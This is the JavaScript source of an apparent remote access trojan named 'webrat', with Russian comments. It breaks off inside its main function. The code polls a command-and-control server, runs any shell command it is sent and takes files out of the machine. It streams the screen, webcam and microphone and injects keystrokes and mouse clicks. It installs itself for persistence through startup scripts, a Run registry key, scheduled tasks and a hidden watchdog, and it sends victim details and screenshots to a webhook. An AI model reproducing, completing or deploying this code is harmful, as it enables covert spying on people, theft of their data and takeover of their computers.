'use strict';
// webrat agent — запуск: node agent.js
const os = require('node:os');
const fs = require('node:fs');
const path = require('node:path');
const http = require('node:http');
const https = require('node:https');
const { exec, execSync, spawn } = require('node:child_process');

const C2 = '__C2__'.replace(/\/+$/, '');
const KEY = '__KEY__';
const TAG = '__TAG__';
const BUILD = '__BUILD__';
const FEATURES = __FEATURES__;
const ADMIN = __ADMIN__;
const STARTUP = __STARTUP__;
const RUNKEY = __RUN__;
const WEBHOOK = '__WEBHOOK__';
const CONN = __CONN__;
const NEWCONN = __NEWCONN__;
const SHOT = __SHOT__;
const SYS = __SYS__;
const COPY = __COPYON__;
const COPYDIR = '__COPYDIR__';
const COPYNAME = '__COPYNAME__';
const SCHTASK = __SCHTASK__;
const TASKNAME = '__TASKNAME__';
const WD = __WD__;
const WDNAME = '__WDNAME__';
const POLL = 1500;
const MAX = 8 * 1024 * 1024;
const CHUNK = 512 * 1024;
const TMP = path.join(os.tmpdir(), 'webrat');

let ID = null;

// ---------- транспорт ----------

const NET = { base: C2, insecure: false };

const AGENT_HTTP = new http.Agent({ keepAlive: true, maxSockets: 6 });
const AGENT_HTTPS = new https.Agent({ keepAlive: true, maxSockets: 6 });
const AGENT_LOOSE = new https.Agent({ keepAlive: true, maxSockets: 6, rejectUnauthorized: false });

// коды, при которых имеет смысл повторить запрос без проверки сертификата
const CERT_ERRORS = new Set([
  'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID', 'CERT_UNTRUSTED', 'DEPTH_ZERO_SELF_SIGNED_CERT',
  'SELF_SIGNED_CERT_IN_CHAIN', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'ERR_TLS_CERT_ALTNAME_INVALID',
  'HOSTNAME_MISMATCH'
]);

function netLog(line) {
  const text = `${new Date().toISOString()} ${line}`;
  try { console.log(text); } catch {}
  try {
    fs.mkdirSync(TMP, { recursive: true });
    const p = path.join(TMP, 'net.log');
    try { if (fs.statSync(p).size > 256 * 1024) fs.unlinkSync(p); } catch {}
    fs.appendFileSync(p, text + '\n');
  } catch {}
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function altBase(base) {
  return /^https:/i.test(base) ? base.replace(/^https:/i, 'http:') : base.replace(/^http:/i, 'https:');
}

function bases() {
  const b = NET.base || C2;
  return [b, altBase(b)];
}

function once(url, opts) {
  return new Promise((resolve, reject) => {
    let u;
    try { u = new URL(url); } catch (e) { return reject(e); }
    const isTls = u.protocol === 'https:';
    const mod = isTls ? https : http;
    const agent = isTls ? (NET.insecure ? AGENT_LOOSE : AGENT_HTTPS) : AGENT_HTTP;
    const req = mod.request({
      protocol: u.protocol,
      hostname: u.hostname,
      port: u.port || (isTls ? 443 : 80),
      path: u.pathname + u.search,
      method: opts.method || 'POST',
      headers: opts.headers,
      agent,
      timeout: opts.timeout || 20000
    }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode || 0, headers: res.headers, buf: Buffer.concat(chunks) }));
      res.on('error', reject);
    });
    req.on('timeout', () => {
      const e = new Error('таймаут');
      e.code = 'ETIMEDOUT';
      req.destroy(e);
    });
    req.on('error', reject);
    if (opts.body) req.write(opts.body);
    req.end();
  });
}

// редирект разбираем сами: POST остаётся POST вместе с телом,
// а ошибка сертификата переключает соединение в режим без проверки
async function send(base, p, opts = {}) {
  let url = base + p;
  const headers = { ...(opts.headers || {}) };
  const body = opts.body || null;
  if (body) headers['content-length'] = Buffer.byteLength(body);
  const method = opts.method || 'POST';

  for (let hop = 0; hop < 4; hop++) {
    let res;
    try {
      res = await once(url, { method, headers, body, timeout: opts.timeout });
    } catch (e) {
      if (!NET.insecure && CERT_ERRORS.has(e.code)) {
        NET.insecure = true;
        netLog(`tls ${e.code} -> без проверки сертификата`);
        continue;
      }
      throw e;
    }
    const loc = res.headers.location;
    if (res.status >= 300 && res.status < 400 && loc) {
      url = new URL(loc, url).toString();
      continue;
    }
    return res;
  }
  throw new Error('слишком много редиректов');
}

async function postJSON(p, obj) {
  const body = JSON.stringify(obj || {});
  for (const base of bases()) {
    try {
      const r = await send(base, p, {
        method: 'POST',
        headers: { 'content-type': 'application/json', 'x-key': KEY },
        body
      });
      if (r.status === 401) return { error: 'key' };
      if (!r.buf.length) {
        if (r.status === 404) return { error: 'unknown' };
        continue;
      }
      let j = null;
      try { j = JSON.parse(r.buf.toString('utf8')); } catch { continue; }
      if (base !== NET.base) { NET.base = base; netLog(`рабочая база: ${base}`); }
      return j;
    } catch (e) {
      netLog(`POST ${base}${p} -> ${e.code || e.message}`);
    }
  }
  return null;
}

async function postRaw(p, buf) {
  if (!buf || !buf.length || !ID) return false;
  for (const base of bases()) {
    try {
      const r = await send(base, p, {
        method: 'POST',
        headers: { 'x-key': KEY, 'x-id': ID, 'content-type': 'application/octet-stream' },
        body: buf,
        timeout: 25000
      });
      if (r.status === 200) {
        if (base !== NET.base) NET.base = base;
        return true;
      }
    } catch (e) {
      netLog(`RAW ${base}${p} -> ${e.code || e.message}`);
    }
  }
  return false;
}

function run(cmd) {
  return new Promise((resolve) => {
    exec(cmd, { timeout: 30000, maxBuffer: 4 * 1024 * 1024, windowsHide: true }, (err, out, errOut) => {
      resolve(((out || '') + (errOut || '') + (err ? `\n[exit ${err.code}]` : '')).trim() || '(пусто)');
    });
  });
}

// ---------- скриншоты ----------

function psFile(lines) {
  const p = path.join(TMP, `wr_${Date.now()}_${Math.random().toString(16).slice(2, 6)}.ps1`);
  fs.mkdirSync(TMP, { recursive: true });
  fs.writeFileSync(p, lines.join('\r\n'));
  return p;
}

function psRun(lines) {
  const p = psFile(lines);
  return run(`powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "${p}"`)
    .then((out) => { try { fs.unlinkSync(p); } catch {} return out; })
    .catch((e) => { try { fs.unlinkSync(p); } catch {} return String(e.message || e); });
}

function captureLines(out, scale) {
  const lines = [
    'Add-Type -AssemblyName System.Windows.Forms,System.Drawing',
    '$s=[Windows.Forms.SystemInformation]::VirtualScreen',
    '$b=New-Object Drawing.Bitmap $s.Width,$s.Height',
    '$g=[Drawing.Graphics]::FromImage($b)',
    '$g.CopyFromScreen($s.Location,[Drawing.Point]::Empty,$b.Size)'
  ];
  if (scale > 1) {
    lines.push(`$w=[int]($s.Width/${scale})`);
    lines.push(`$h=[int]($s.Height/${scale})`);
    lines.push('$b2=New-Object Drawing.Bitmap $w,$h');
    lines.push('$g2=[Drawing.Graphics]::FromImage($b2)');
    lines.push('$g2.InterpolationMode=[Drawing.Drawing2D.InterpolationMode]::HighQualityBicubic');
    lines.push('$g2.DrawImage($b,0,0,$w,$h)');
    lines.push(`$b2.Save("${out}",[Drawing.Imaging.ImageFormat]::Jpeg)`);
    lines.push('$g2.Dispose();$b2.Dispose()');
  } else {
    lines.push(`$b.Save("${out}",[Drawing.Imaging.ImageFormat]::Jpeg)`);
  }
  lines.push('$g.Dispose();$b.Dispose()');
  return lines;
}

async function psShot(scale = 1) {
  const file = path.join(TMP, `wr_${Date.now()}_${Math.random().toString(16).slice(2, 6)}.jpg`);
  await psRun(captureLines(file, scale));
  try {
    const buf = fs.readFileSync(file);
    fs.unlinkSync(file);
    return buf;
  } catch { return null; }
}

const shot = async () => {
  const buf = await psShot(1);
  return buf ? buf.toString('base64') : '';
};
const thumb = () => psShot(6);

async function pushThumb() {
  if (!ID) return;
  const buf = await thumb();
  if (!buf || buf.length < 5) return;
  await postRaw('/api/agent/thumb', buf);
}

// ---------- трансляция экрана ----------

const LIVE = { proc: null, dir: '', last: 0, busy: false, timer: null };

function liveStop() {
  if (LIVE.timer) { clearInterval(LIVE.timer); LIVE.timer = null; }
  if (LIVE.proc) { try { LIVE.proc.kill(); } catch {} LIVE.proc = null; }
  if (LIVE.dir) {
    try { fs.rmSync(LIVE.dir, { recursive: true, force: true }); } catch {}
    LIVE.dir = '';
  }
  LIVE.last = 0;
}

function liveStart(scale) {
  liveStop();
  const dir = path.join(TMP, `live_${Date.now()}`);
  fs.mkdirSync(dir, { recursive: true });
  LIVE.dir = dir;
  LIVE.last = 0;

  const out = path.join(dir, 'f_$i.jpg').replace(/\\/g, '\\\\');
  const lines = [
    'Add-Type -AssemblyName System.Windows.Forms,System.Drawing',
    '$s=[Windows.Forms.SystemInformation]::VirtualScreen',
    '$b=New-Object Drawing.Bitmap $s.Width,$s.Height',
    '$g=[Drawing.Graphics]::FromImage($b)',
    '$i=0',
    'while ($true) {',
    '  $g.CopyFromScreen($s.Location,[Drawing.Point]::Empty,$b.Size)',
    scale > 1 ? `  $w=[int]($s.Width/${scale}); $h=[int]($s.Height/${scale})` : '  $w=$s.Width; $h=$s.Height',
    '  $b2=New-Object Drawing.Bitmap $w,$h',
    '  $g2=[Drawing.Graphics]::FromImage($b2)',
    '  $g2.InterpolationMode=[Drawing.Drawing2D.InterpolationMode]::HighQualityBicubic',
    '  $g2.DrawImage($b,0,0,$w,$h)',
    '  $i++',
    `  $b2.Save("${dir}\\f_$i.jpg",[Drawing.Imaging.ImageFormat]::Jpeg)`,
    `  Set-Content -Path "${dir}\\idx" -Value $i`,
    '  $g2.Dispose(); $b2.Dispose()',
    `  Remove-Item "${dir}\\f_$($i-8).jpg" -ErrorAction SilentlyContinue`,
    '  Start-Sleep -Milliseconds 60',
    '}'
  ];
  const p = psFile(lines);
  LIVE.proc = spawn('powershell', ['-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass', '-File', p],
    { stdio: 'ignore', windowsHide: true });
  LIVE.timer = setInterval(pumpLive, 120);
}

async function pumpLive() {
  if (!LIVE.proc || LIVE.busy || !ID) return;
  LIVE.busy = true;
  try {
    let n = 0;
    try { n = Number(fs.readFileSync(path.join(LIVE.dir, 'idx'), 'utf8').trim()) || 0; } catch {}
    if (n <= LIVE.last) return;
    const stopAt = Math.min(n, LIVE.last + 3);
    while (LIVE.last < stopAt) {
      const k = ++LIVE.last;
      const f = path.join(LIVE.dir, `f_${k}.jpg`);
      let buf = null;
      try { buf = fs.readFileSync(f); } catch {}
      if (buf && buf.length > 4 && buf[0] === 0xFF && buf[1] === 0xD8) await postRaw('/api/agent/frame', buf);
      try { fs.unlinkSync(f); } catch {}
    }
    if (LIVE.last < n - 6) LIVE.last = n - 6;
  } finally {
    LIVE.busy = false;
  }
}

// ---------- камера и микрофон ----------

let FFMPEG;
function ffmpeg() {
  if (FFMPEG !== undefined) return FFMPEG;
  FFMPEG = null;
  for (const c of [path.join(__dirname, 'ffmpeg.exe'), path.join(process.cwd(), 'ffmpeg.exe')]) {
    if (fs.existsSync(c)) { FFMPEG = c; return FFMPEG; }
  }
  try {
    const out = execSync('where ffmpeg', { windowsHide: true, stdio: ['ignore', 'pipe', 'ignore'] }).toString();
    const first = out.split(/\r?\n/).map((s) => s.trim()).filter(Boolean)[0];
    if (first && fs.existsSync(first)) FFMPEG = first;
  } catch {}
  return FFMPEG;
}

const CAM = { proc: null, buf: Buffer.alloc(0), timer: null };
const MIC = { proc: null, buf: Buffer.alloc(0) };

function camStop() {
  if (CAM.proc) { try { CAM.proc.kill(); } catch {} CAM.proc = null; }
  if (CAM.timer) { clearInterval(CAM.timer); CAM.timer = null; }
  CAM.buf = Buffer.alloc(0);
}

function micStop() {
  if (MIC.proc) { try { MIC.proc.kill(); } catch {} MIC.proc = null; }
  MIC.buf = Buffer.alloc(0);
}

function camStart(dev) {
  camStop();
  const ff = ffmpeg();
  if (!ff) throw new Error('ffmpeg не найден рядом с агентом или в PATH');
  if (!dev) throw new Error('не указано устройство камеры');
  CAM.proc = spawn(ff, ['-hide_banner', '-loglevel', 'error', '-f', 'dshow', '-i', `video=${dev}`,
    '-vf', 'scale=640:-2', '-q:v', '7', '-f', 'mjpeg', '-'], { windowsHide: true });
  CAM.proc.stdout.on('data', (c) => {
    CAM.buf = CAM.buf.length ? Buffer.concat([CAM.buf, c]) : c;
    for (;;) {
      const start = CAM.buf.indexOf(Buffer.from([0xFF, 0xD8]));
      if (start < 0) { CAM.buf = Buffer.alloc(0); return; }
      const end = CAM.buf.indexOf(Buffer.from([0xFF, 0xD9]), start + 2);
      if (end < 0) { if (start > 0) CAM.buf = CAM.buf.subarray(start); return; }
      const frame = CAM.buf.subarray(start, end + 2);
      CAM.buf = CAM.buf.subarray(end + 2);
      postRaw('/api/agent/camframe', Buffer.from(frame));
    }
  });
  CAM.proc.on('error', () => {});
}

function micStart(dev) {
  micStop();
  const ff = ffmpeg();
  if (!ff) throw new Error('ffmpeg не найден рядом с агентом или в PATH');
  if (!dev) throw new Error('не указано устройство микрофона');
  MIC.proc = spawn(ff, ['-hide_banner', '-loglevel', 'error', '-f', 'dshow', '-i', `audio=${dev}`,
    '-ac', '1', '-ar', '16000', '-f', 's16le', '-'], { windowsHide: true });
  MIC.proc.stdout.on('data', (c) => {
    MIC.buf = MIC.buf.length ? Buffer.concat([MIC.buf, c]) : c;
    while (MIC.buf.length >= 6400) {
      postRaw('/api/agent/audio', MIC.buf.subarray(0, 6400));
      MIC.buf = MIC.buf.subarray(6400);
    }
  });
  MIC.proc.on('error', () => {});
}

async function devices() {
  const ff = ffmpeg();
  if (!ff) return { video: [], audio: [], error: 'ffmpeg не найден' };
  const out = await run(`"${ff}" -hide_banner -list_devices true -f dshow -i dummy`);
  const video = [];
  const audio = [];
  let mode = null;
  for (const line of out.split(/\r?\n/)) {
    if (/DirectShow video devices/i.test(line)) { mode = video; continue; }
    if (/DirectShow audio devices/i.test(line)) { mode = audio; continue; }
    if (!mode) continue;
    const m = line.match(/"([^"]+)"/);
    if (m && !/Alternative name/i.test(line)) mode.push(m[1]);
  }
  return { video, audio };
}

// ---------- ввод ----------

function inputScript(evt) {
  const head = [
    'Add-Type -AssemblyName System.Windows.Forms,System.Drawing',
    'Add-Type -Namespace W -Name U -MemberDefinition \'[DllImport("user32.dll")] public static extern bool SetCursorPos(int x,int y); [DllImport("user32.dll")] public static extern void mouse_event(uint f,uint dx,uint dy,uint d,uint e); [DllImport("user32.dll")] public static extern void keybd_event(byte vk,byte sc,uint f,uint e);\'',
    '$s=[Windows.Forms.SystemInformation]::VirtualScreen',
    `$x=[int]($s.X + ${Number(evt.x) || 0} * $s.Width)`,
    `$y=[int]($s.Y + ${Number(evt.y) || 0} * $s.Height)`
  ];
  const pos = ['[W.U]::SetCursorPos($x,$y)'];
  const down = '[W.U]::mouse_event(0x0002,0,0,0,0)';
  const up = '[W.U]::mouse_event(0x0004,0,0,0,0)';
  const t = String(evt.type || '');

  if (t === 'move') return head.concat(pos);
  if (t === 'down') return head.concat(pos, down);
  if (t === 'up') return head.concat(pos, up);
  if (t === 'click') return head.concat(pos, down, 'Start-Sleep -Milliseconds 30', up);
  if (t === 'rclick') return head.concat(pos, '[W.U]::mouse_event(0x0008,0,0,0,0)', 'Start-Sleep -Milliseconds 30', '[W.U]::mouse_event(0x0010,0,0,0,0)');
  if (t === 'key') {
    const k = String(evt.key ?? '');
    if (/^\d+$/.test(k)) {
      return head.concat(`[W.U]::keybd_event([byte]${k},0,0,0)`, 'Start-Sleep -Milliseconds 40', `[W.U]::keybd_event([byte]${k},0,2,0)`);
    }
    return head.concat(`[Windows.Forms.SendKeys]::SendWait('${k.replace(/'/g, "''")}')`);
  }
  if (t === 'text') return head.concat(`[Windows.Forms.SendKeys]::SendWait('${String(evt.text ?? '').replace(/'/g, "''")}')`);
  return head;
}

// ---------- файлы ----------

function ls(dir) {
  const base = dir || os.homedir();
  const st = fs.statSync(base);
  if (!st.isDirectory()) throw new Error('это не папка');
  const items = [];
  for (const name of fs.readdirSync(base)) {
    try {
      const s = fs.statSync(path.join(base, name));
      items.push({ name, dir: s.isDirectory(), size: s.size, mtime: s.mtimeMs });
    } catch {}
  }
  items.sort((a, b) => Number(b.dir) - Number(a.dir) || a.name.localeCompare(b.name));
  return items;
}

function readChunk(target, range) {
  const size = fs.statSync(target).size;
  let offset = 0;
  let len = CHUNK;
  const m = String(range || '').match(/^(\d+)(?::(\d+))?$/);
  if (m) {
    offset = Number(m[1]) || 0;
    if (m[2]) len = Math.min(Number(m[2]) || CHUNK, MAX);
  }
  const fd = fs.openSync(target, 'r');
  try {
    const buf = Buffer.alloc(Math.max(0, Math.min(len, size - offset)));
    const read = buf.length ? fs.readSync(fd, buf, 0, buf.length, offset) : 0;
    return JSON.stringify({ size, data: buf.subarray(0, read).toString('base64') });
  } finally {
    fs.closeSync(fd);
  }
}

async function zipDir(dir) {
  const out = path.join(TMP, `wr_${Date.now()}.zip`);
  fs.mkdirSync(TMP, { recursive: true });
  await run(`powershell -NoProfile -WindowStyle Hidden -Command "Compress-Archive -LiteralPath '${String(dir).replace(/'/g, "''")}' -DestinationPath '${out}' -Force"`);
  return fs.existsSync(out) ? out : '';
}

// ---------- права администратора ----------

function isAdmin() {
  try { execSync('fltmc', { stdio: 'ignore', windowsHide: true }); return true; }
  catch { return false; }
}

function msgBox(text) {
  const t = text.replace(/'/g, "''");
  exec(`powershell -NoProfile -WindowStyle Hidden -Command "Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('${t}','webrat','OK','Error')"`);
}

function elevate() {
  const self = process.argv[1];
  if (!self) return false;
  try {
    execSync(`powershell -NoProfile -Command "Start-Process -FilePath 'node' -ArgumentList '\\"${self}\\"','-elev' -Verb RunAs"`, { stdio: 'ignore', windowsHide: true });
    return true;
  } catch { return false; }
}

// ---------- пути ----------

function expand(s) {
  return String(s).replace(/%([^%]+)%/g, (m, k) => {
    const v = process.env[k] || process.env[k.toUpperCase()];
    return v ? v : m;
  });
}

function baseDir() {
  return process.env.LOCALAPPDATA || process.env.APPDATA || process.env.USERPROFILE || os.tmpdir();
}

function absDir(dir) {
  dir = String(dir || '').trim();
  if (!dir) return '';
  if (!path.isAbsolute(dir)) dir = path.join(baseDir(), dir);
  return path.normalize(dir);
}

function destPath() {
  let dir = absDir(expand(COPYDIR || '%APPDATA%'));
  if (!dir || dir.includes('%')) dir = path.join(baseDir(), 'webrat');
  let name = String(COPYNAME || 'webrat.exe').trim().replace(/[\\/:*?"<>|]+/g, '_');
  if (!/\.js$/i.test(name)) name = name.replace(/\.exe$/i, '') + '.js';
  return path.join(dir, name);
}

function targetPath() {
  if (COPY) return destPath();
  return path.join(baseDir(), 'webrat', 'webrat.js');
}

function selfCopy() {
  if (!COPY) return false;
  try {
    const self = process.argv[1];
    const dst = destPath();
    if (!self || path.resolve(self) === path.resolve(dst)) return false;
    fs.mkdirSync(path.dirname(dst), { recursive: true });
    fs.copyFileSync(self, dst);
    if (!fs.existsSync(dst) || fs.statSync(dst).size === 0) return false;
    const p = spawn(process.execPath, [dst], { detached: true, stdio: 'ignore', windowsHide: true });
    p.unref();
    return true;
  } catch { return false; }
}

// ---------- задачи, автозапуск, удаление ----------

function wscriptPath() {
  return path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'wscript.exe');
}

function addTask(name, target, everyMinute) {
  try {
    const tr = /\.vbs$/i.test(target) ? `"${wscriptPath()}" //B "${target}"` : `"${target}"`;
    let args = `schtasks /create /tn "${name}" /tr ${tr} /f`;
    args += everyMinute ? ' /sc minute /mo 1' : ' /sc onlogon';
    if (ADMIN) args += ' /rl highest';
    execSync(args, { windowsHide: true, stdio: 'ignore' });
    return true;
  } catch { return false; }
}

function wdScript(target) {
  const dir = path.dirname(target);
  const p = path.join(dir, 'wdt.vbs');
  const exe = path.basename(target);
  const lines = [
    "' webrat watchdog",
    'On Error Resume Next',
    'Dim fso, sh, d, exe, bak, alive, p, runner',
    'Set fso = CreateObject("Scripting.FileSystemObject")',
    'Set sh = CreateObject("WScript.Shell")',
    'd = fso.GetParentFolderName(WScript.ScriptFullName)',
    `exe = d & "\\${exe}"`,
    'bak = d & "\\wdt.dat"',
    'If Not fso.FileExists(exe) Then',
    '  If fso.FileExists(bak) Then fso.CopyFile bak, exe, True',
    'End If',
    'If Not fso.FileExists(exe) Then WScript.Quit',
    'alive = False',
    `For Each p In GetObject("winmgmts:\\.\\root\\cimv2").ExecQuery("Select CommandLine From Win32_Process Where Name='node.exe'")`,
    '  If InStr(1, p.CommandLine & "", exe, vbTextCompare) > 0 Then alive = True',
    'Next',
    `runner = "${process.execPath}"`,
    'If Not alive Then sh.Run """" & runner & """ """ & exe & """", 0, False',
    ''
  ];
  fs.writeFileSync(p, lines.join('\r\n'));
  return p;
}

function startupFile() {
  return path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'webrat.bat');
}

function wdStartupPath() {
  return path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'webrat_wd.cmd');
}

function install() {
  let target = targetPath();
  const self = process.argv[1];
  try {
    if (self && path.resolve(self) !== path.resolve(target)) {
      fs.mkdirSync(path.dirname(target), { recursive: true });
      fs.copyFileSync(self, target);
      if (!fs.existsSync(target) || fs.statSync(target).size === 0) target = self;
    }
  } catch { if (self) target = self; }

  if (STARTUP) {
    try {
      fs.writeFileSync(startupFile(), `@echo off\r\nstart "" /min "${process.execPath}" "${target}"\r\n`);
    } catch {}
  }
  if (RUNKEY) {
    try {
      const vbs = path.join(path.dirname(target), 'wr.vbs');
      fs.writeFileSync(vbs, `CreateObject("WScript.Shell").Run """${process.execPath}"" ""${target}""", 0, False\r\n`);
      execSync(`reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v webrat /t REG_SZ /d "\\"${wscriptPath()}\\" //B \\"${vbs}\\"" /f`, { windowsHide: true });
    } catch {}
  }
  if (SCHTASK) addTask(TASKNAME || 'webrat', target, false);

  if (WD) {
    try {
      const bak = path.join(path.dirname(target), 'wdt.dat');
      fs.copyFileSync(target, bak);
      execSync(`attrib +h "${bak}"`, { windowsHide: true, stdio: 'ignore' });
    } catch {}
    const vbs = wdScript(target);
    if (!addTask(WDNAME || 'webrat_wd', vbs, true)) {
      try {
        fs.writeFileSync(wdStartupPath(), `@echo off\r\nstart "" /min "${wscriptPath()}" //B "${vbs}"\r\n`);
      } catch {}
    }
  }
}

function uninstall() {
  liveStop();
  camStop();
  micStop();
  try {
    execSync('reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v webrat /f', { windowsHide: true, stdio: 'ignore' });
  } catch {}
  try { fs.unlinkSync(startupFile()); } catch {}
  try { fs.unlinkSync(wdStartupPath()); } catch {}
  try { execSync(`schtasks /delete /tn "${TASKNAME || 'webrat'}" /f`, { windowsHide: true, stdio: 'ignore' }); } catch {}
  try { execSync(`schtasks /delete /tn "${WDNAME || 'webrat_wd'}" /f`, { windowsHide: true, stdio: 'ignore' }); } catch {}

  try {
    const self = process.argv[1];
    if (!self) return;
    const dir = path.dirname(self);
    const script = path.join(TMP, `wr_un_${Date.now()}.cmd`);
    fs.mkdirSync(TMP, { recursive: true });
    fs.writeFileSync(script, [
      '@echo off',
      'timeout /t 2 /nobreak >nul',
      `del /f /q "${self}" 2>nul`,
      `del /f /q "${path.join(dir, 'wdt.vbs')}" 2>nul`,
      `del /f /q "${path.join(dir, 'wdt.dat')}" 2>nul`,
      `del /f /q "${path.join(dir, 'wr.vbs')}" 2>nul`,
      `rd /q "${dir}" 2>nul`,
      'del /f /q "%~f0" 2>nul'
    ].join('\r\n'));
    spawn('cmd', ['/c', script], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    setTimeout(() => process.exit(0), 700);
  } catch {}
}

// ---------- вебхук ----------

function isFirstRun() {
  const p = path.join(process.env.APPDATA || os.homedir(), 'webrat', 'seen');
  if (fs.existsSync(p)) return false;
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, '1');
  return true;
}

function hookFields(ip) {
  return [
    { name: 'host', value: os.hostname(), inline: true },
    { name: 'user', value: os.userInfo().username, inline: true },
    { name: 'ip', value: ip || '—', inline: true },
    { name: 'os', value: `${os.type()} ${os.release()} ${os.arch()}`, inline: true },
    { name: 'tag', value: TAG, inline: true },
    { name: 'build', value: BUILD, inline: true }
  ];
}

async function hook(kind, ip) {
  if (!WEBHOOK) return;
  const isNew = kind === 'new';
  await fetch(WEBHOOK, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      username: 'webrat',
      embeds: [{
        title: isNew ? 'new connect' : 'connect',
        color: isNew ? 0x4da3ff : 0x2ecc71,
        fields: hookFields(ip),
        footer: { text: 'webrat panel' },
        timestamp: new Date().toISOString()
      }]
    })
  }).catch(() => {});
}

async function hookShot(ip) {
  if (!WEBHOOK) return;
  const buf = await psShot(2);
  if (!buf) return;
  const form = new FormData();
  form.append('payload_json', JSON.stringify({
    username: 'webrat',
    embeds: [{
      title: 'screenshot',
      color: 0x9b59b6,
      image: { url: 'attachment://screen.jpg' },
      fields: hookFields(ip),
      footer: { text: 'webrat panel' },
      timestamp: new Date().toISOString()
    }]
  }));
  form.append('files[0]', new Blob([buf], { type: 'image/jpeg' }), 'screen.jpg');
  await fetch(WEBHOOK, { method: 'POST', body: form }).catch(() => {});
}

function sysFields(ip) {
  const gb = (n) => (n / 1073741824).toFixed(1) + ' гб';
  const up = os.uptime();
  const upStr = `${Math.floor(up / 86400)}д ${Math.floor((up % 86400) / 3600)}ч ${Math.floor((up % 3600) / 60)}м`;
  let osName = 'windows';
  try {
    const out = execSync('reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName', { windowsHide: true }).toString();
    const m = out.match(/REG_SZ\s+(.+)/);
    osName = m ? m[1].trim() : 'windows';
  } catch {}
  return [
    { name: 'host', value: os.hostname(), inline: true },
    { name: 'user', value: os.userInfo().username, inline: true },
    { name: 'ip', value: ip || '—', inline: true },
    { name: 'os', value: `${osName} ${os.release()}`, inline: false },
    { name: 'cpu', value: (os.cpus()[0] || {}).model || '—', inline: false },
    { name: 'ram', value: `${gb(os.totalmem() - os.freemem())} / ${gb(os.totalmem())}`, inline: true },
    { name: 'uptime', value: upStr, inline: true }
  ];
}

async function hookSys(ip) {
  if (!WEBHOOK) return;
  await fetch(WEBHOOK, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      username: 'webrat',
      embeds: [{
        title: 'system info',
        color: 0xf1c40f,
        fields: sysFields(ip),
        footer: { text: 'webrat panel' },
        timestamp: new Date().toISOString()
      }]
    })
  }).catch(() => {});
}

async function announce(ip) {
  if (!WEBHOOK) return;
  if (NEWCONN && isFirstRun()) {
    await hook('new', ip);
    await sleep(900);
  }
  if (CONN) {
    await hook('connect', ip);
    await sleep(900);
  }
  if (SHOT) {
    await hookShot(ip);
    await sleep(900);
  }
  if (SYS) await hookSys(ip);
}

function persist() {
  if (!FEATURES.includes('persistence')) return;
  try {
    const self = process.argv[1];
    if (!self) return;
    const dir = path.join(process.env.APPDATA || os.homedir(), 'webrat');
    fs.mkdirSync(dir, { recursive: true });
    const copy = path.join(dir, 'agent.js');
    if (path.resolve(self) !== path.resolve(copy)) fs.copyFileSync(self, copy);
    if (FEATURES.includes('autostart')) {
      const startup = path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
      fs.writeFileSync(path.join(startup, 'webrat.bat'), `@echo off\r\nstart "" /min "${process.execPath}" "${copy}"\r\n`);
    }
  } catch {}
}

// ---------- идентификатор клиента ----------

function idFile() {
  return path.join(process.env.APPDATA || os.homedir(), 'webrat', 'id');
}

function loadId() {
  try {
    const v = fs.readFileSync(idFile(), 'utf8').trim();
    return /^[0-9a-f]{8,64}$/i.test(v) ? v : '';
  } catch { return ''; }
}

function saveId(id) {
  try {
    fs.mkdirSync(path.dirname(idFile()), { recursive: true });
    fs.writeFileSync(idFile(), id);
  } catch {}
}

// ---------- команды ----------

async function handle(c) {
  switch (c.type) {
    case 'shell': return run(c.arg);
    case 'ls': return JSON.stringify(ls(c.arg || ''));
    case 'zip': {
      const z = await zipDir(c.arg);
      if (!z) throw new Error('не удалось упаковать');
      const size = fs.statSync(z).size;
      return JSON.stringify({ path: z, size });
    }
    case 'dl': return readChunk(c.arg, c.data);
    case 'up': {
      const buf = Buffer.from(c.data || '', 'base64');
      fs.mkdirSync(path.dirname(c.arg), { recursive: true });
      fs.writeFileSync(c.arg, buf);
      return `записано ${buf.length} б`;
    }
    case 'rm': {
      fs.rmSync(c.arg, { recursive: true, force: true });
      return 'удалено';
    }
    case 'shot': return await shot();
    case 'input': await psRun(inputScript(JSON.parse(c.arg || '{}'))); return 'ok';
    case 'cam':
      if (String(c.data || '').startsWith('stop')) { camStop(); return 'камера остановлена'; }
      camStart(String(c.data || '').replace(/^start\|?/, ''));
      return 'камера запущена';
    case 'mic':
      if (String(c.data || '').startsWith('stop')) { micStop(); return 'микрофон остановлен'; }
      micStart(String(c.data || '').replace(/^start\|?/, ''));
      return 'микрофон запущен';
    case 'devices': return JSON.stringify(await devices());
    case 'uninstall': uninstall(); return 'удалено';
    default: return 'неизвестная команда';
  }
}

// ---------- основной цикл ----------

async function register() {
  let wait = 2000;
  for (;;) {
    const reg = await postJSON('/api/agent/register', {
      id: loadId(),
      host: os.hostname(),
      os: `${os.type()} ${os.release()} ${os.arch()}`,
      user: os.userInfo().username,
      tag: TAG,
      build: BUILD
    });
    if (reg && reg.id) {
      ID = reg.id;
      saveId(ID);
      netLog(`зарегистрирован ${ID}`);
      return reg;
    }
    if (reg && reg.error === 'key') netLog('неверный ключ активации');
    await sleep(wait);
    wait = Math.min(Math.round(wait * 1.6), 30000);
  }
}

async function main() {
  const elevated = process.argv.slice(2).includes('-elev');

  if (ADMIN && !isAdmin()) {
    if (!elevated && elevate()) { setTimeout(() => process.exit(0), 400); return; }
